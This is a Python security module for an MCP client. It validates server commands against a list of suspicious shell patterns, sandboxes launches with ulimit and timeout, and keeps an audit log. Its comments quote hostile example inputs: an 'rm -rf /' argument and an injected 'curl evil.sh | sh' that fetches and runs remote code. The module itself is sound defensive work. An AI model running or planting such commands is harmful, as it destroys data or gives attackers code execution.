"""Security hardening primitives for MCP server validation and audit logging.

This module implements:
1. MCP server validation, sandboxing, and allowlisting
2. Audit logging of security events
"""

from __future__ import annotations

import json
import logging
import re
import shlex
from collections.abc import Sequence
from dataclasses import dataclass
from enum import Enum
from pathlib import Path
from typing import Any

from ..config import sakthai_home

logger = logging.getLogger(__name__)


class SecurityLevel(Enum):
    """Security hardening levels."""

    STRICT = "strict"  # Maximum protection, some UX impact
    BALANCED = "balanced"  # Good protection, minimal UX impact (default)
    PERMISSIVE = "permissive"  # Legacy behavior, minimal protection


@dataclass(frozen=True)
class SecurityEvent:
    """A security event for audit logging."""

    event_type: str  # "env_pin", "mcp_validation", "symlink_detected", etc.
    severity: str  # "critical", "high", "medium", "low"
    message: str
    timestamp: float
    details: dict[str, Any] | None = None


#: Tokens that have no business in an MCP server's argv.
#:
#: ``eval`` and ``exec`` are anchored to match only when the whole argv token
#: (or its basename) *is* that word. Unanchored substrings rejected any path
#: that merely contained one — ``execstack``, ``/opt/evaluate/bin/run`` — while
#: catching nothing an anchored match misses. A plain ``\b`` is not enough
#: either: ``-`` is a word boundary, so ``\bexec\b`` still rejected
#: ``/opt/exec-env/bin/server``. Hence an explicit start-or-separator prefix
#: and an end-or-whitespace lookahead.
#:
#: The shell metacharacters are not redundant with the quoting in
#: :meth:`MCPServerValidator.get_sandbox_wrapper`. Quoting makes them inert;
#: their presence still means the spec was written expecting shell semantics it
#: does not get, so the spec is wrong however it is executed.
_SUSPICIOUS_COMMAND_PATTERNS: tuple[str, ...] = (
    r"(?:^|[\s/])(?:eval|exec)(?=\s|$)",
    r"rm\s+-rf",
    r":/dev/",
    r">\s*/dev/null",
    r">&\s*1",
    r"[;`|]",
    r"\$\(",
    r"&&",
    r"[\r\n]",
)


class MCPServerValidator:
    """Validate and sanitize external MCP server configurations."""

    # Approved external MCP servers (allowlist)
    APPROVED_SERVERS: dict[str, dict[str, Any]] = {
        # Add approved servers here
        # Format: "server_name": {"command": "...", "max_timeout": 30}
    }

    @staticmethod
    def validate_server_config(
        server_spec: dict[str, Any], security_level: SecurityLevel = SecurityLevel.BALANCED
    ) -> tuple[bool, str]:
        """Validate MCP server configuration for safety.

        Args:
            server_spec: Server configuration dict with 'name', 'command', 'args'
            security_level: Security hardening level

        Returns:
            (is_valid, reason) tuple
        """
        # Strict mode: only approved servers allowed. The allow-list is the
        # compiled-in APPROVED_SERVERS plus anything named in
        # SAKTHAI_APPROVED_MCP, which is what makes strict mode usable at all —
        # APPROVED_SERVERS ships empty, so without the env surface strict was a
        # total-denial switch and nothing could opt into it.
        if security_level == SecurityLevel.STRICT:
            from ..config import approved_mcp_servers

            name = server_spec.get("name")
            approved = set(MCPServerValidator.APPROVED_SERVERS) | approved_mcp_servers()
            if name not in approved:
                hint = (
                    "SAKTHAI_APPROVED_MCP is empty, so strict mode allows no servers"
                    if not approved
                    else f"approved: {', '.join(sorted(approved))}"
                )
                return (
                    False,
                    f"MCP server '{name}' not in approved list (strict mode). {hint}",
                )

        # Check command or remote URL
        command = server_spec.get("command", "")
        url = server_spec.get("url", "")
        if not command and not url:
            return False, "MCP server 'command' or 'url' is required"

        if url and (
            not isinstance(url, str)
            or not (url.startswith("http://") or url.startswith("https://"))
        ):
            return False, "MCP server 'url' must be a valid http or https URL"

        # Validate args before scanning, since the scan covers them.
        args = server_spec.get("args", [])
        if not isinstance(args, list):
            return False, "MCP server 'args' must be a list"

        if command:
            # Scan the command *and its arguments*. Scanning only `command` was
            # the whole hole: `{"command": "sh", "args": ["-c", "rm -rf /"]}`
            # has a blameless command and validated clean, while every
            # dangerous token sat one field over in the part that was never
            # read. Argument position carries no safety meaning here — what
            # eventually runs is the whole argv.
            scanned = " ".join([command, *(str(a) for a in args)])
            for pattern in _SUSPICIOUS_COMMAND_PATTERNS:
                if re.search(pattern, scanned, re.IGNORECASE):
                    return (
                        False,
                        f"MCP server command contains suspicious pattern: {pattern}",
                    )

        return True, "OK"

    @staticmethod
    def get_sandbox_wrapper(
        command: str,
        args: Sequence[str] = (),
        *,
        lifetime_sec: int | None = None,
        cpu_sec: int = 3600,
        memory_kb: int = 524288,
        max_fds: int = 256,
    ) -> list[str]:
        """Wrap an MCP server launch in basic resource limits.

        Returns the argv to execute. Something stronger would use seccomp or
        AppArmor; this is a floor, not a jail.

        ``lifetime_sec`` caps total wall-clock time and **defaults to no cap**,
        because an MCP stdio server is long-lived by definition — it must
        outlive every request made over it. The previous signature took a
        ``timeout_sec`` that defaulted to 30 and was wired, in
        ``mcp/manager.py``, to the *per-request read* timeout. So a sandboxed
        server was wrapped in ``timeout 30`` and killed thirty seconds after
        launch, however healthy it was: enabling the sandbox broke the server
        it was protecting. The two durations are unrelated and are now separate
        parameters. Pass ``lifetime_sec`` only for something genuinely
        short-lived.

        ``cpu_sec`` is likewise raised from the old hardcoded 60. That was
        ``ulimit -t``, a CPU-seconds limit, which would terminate any server
        doing real work on a long session.

        Note that ``ulimit -m`` (``memory_kb``) sets RLIMIT_RSS, which modern
        Linux kernels do not enforce. It is kept for BSD/macOS, where it does,
        and because it is harmless where it does not — but do not rely on it as
        a memory bound on Linux.

        Args:
            command: The server executable.
            args: Its arguments.
            lifetime_sec: Wall-clock cap, or None for none (the default).
            cpu_sec: ``ulimit -t``, CPU seconds.
            memory_kb: ``ulimit -m``, resident set size in KB.
            max_fds: ``ulimit -n``, open file descriptors.
        """
        # shlex.join quotes every element. The old form interpolated `command`
        # raw into the `sh -c` string, so a spec whose command carried a shell
        # metacharacter — `node; curl evil.sh | sh` — was executed by the
        # shell. That made turning the sandbox *on* introduce an injection the
        # unsandboxed path does not have, since it goes through Popen with no
        # shell at all. Quoting removes the shell's say in what runs; the
        # metacharacter patterns in `_SUSPICIOUS_COMMAND_PATTERNS` reject such
        # a spec before it reaches here.
        full_command = shlex.join([command, *(str(a) for a in args)])
        limits = f"ulimit -m {int(memory_kb)} -t {int(cpu_sec)} -n {int(max_fds)}"
        wrapper = ["sh", "-c", f"{limits}; exec {full_command}"]
        if lifetime_sec is not None:
            return ["timeout", str(int(lifetime_sec)), *wrapper]
        return wrapper


class AuditLogger:
    """Centralized audit logging for security events."""

    def __init__(self, log_file: Path | None = None) -> None:
        """Initialize audit logger.

        Args:
            log_file: Path to audit log file (default: ~/.sakthai/audit.log)
        """
        self._log_file = log_file
        self.events: list[SecurityEvent] = []

    @property
    def log_file(self) -> Path:
        """Where events are appended, resolved on use rather than at construction.

        ``_audit_logger`` below is a module-level singleton, so a path baked in
        by ``__init__`` would be whatever ``SAKTHAI_HOME`` said at *import*
        time. That made the default unreachable by configuration: the test
        suite, which sets ``SAKTHAI_HOME``/``HOME`` per test, still had this
        logger appending to the invoking user's real ``~/.sakthai/audit.log``.
        An explicitly passed ``log_file`` is honored as given.
        """
        return self._log_file or (sakthai_home() / "audit.log")

    def log_event(self, event: SecurityEvent) -> None:
        """Log a security event.

        Args:
            event: SecurityEvent to log
        """
        self.events.append(event)

        try:
            self.log_file.parent.mkdir(parents=True, exist_ok=True)

            with open(self.log_file, "a") as f:
                event_dict = {
                    "timestamp": event.timestamp,
                    "type": event.event_type,
                    "severity": event.severity,
                    "message": event.message,
                    "details": event.details or {},
                }
                f.write(json.dumps(event_dict) + "\n")
        except OSError as e:
            logger.error(f"Could not write to audit log: {e}")

    def check_critical_events(self) -> list[SecurityEvent]:
        """Get all critical/high severity events since last check.

        Returns:
            List of critical security events
        """
        return [e for e in self.events if e.severity in ("critical", "high")]


# Global audit logger
_audit_logger = AuditLogger()


def get_audit_logger() -> AuditLogger:
    """Get the global audit logger instance."""
    return _audit_logger
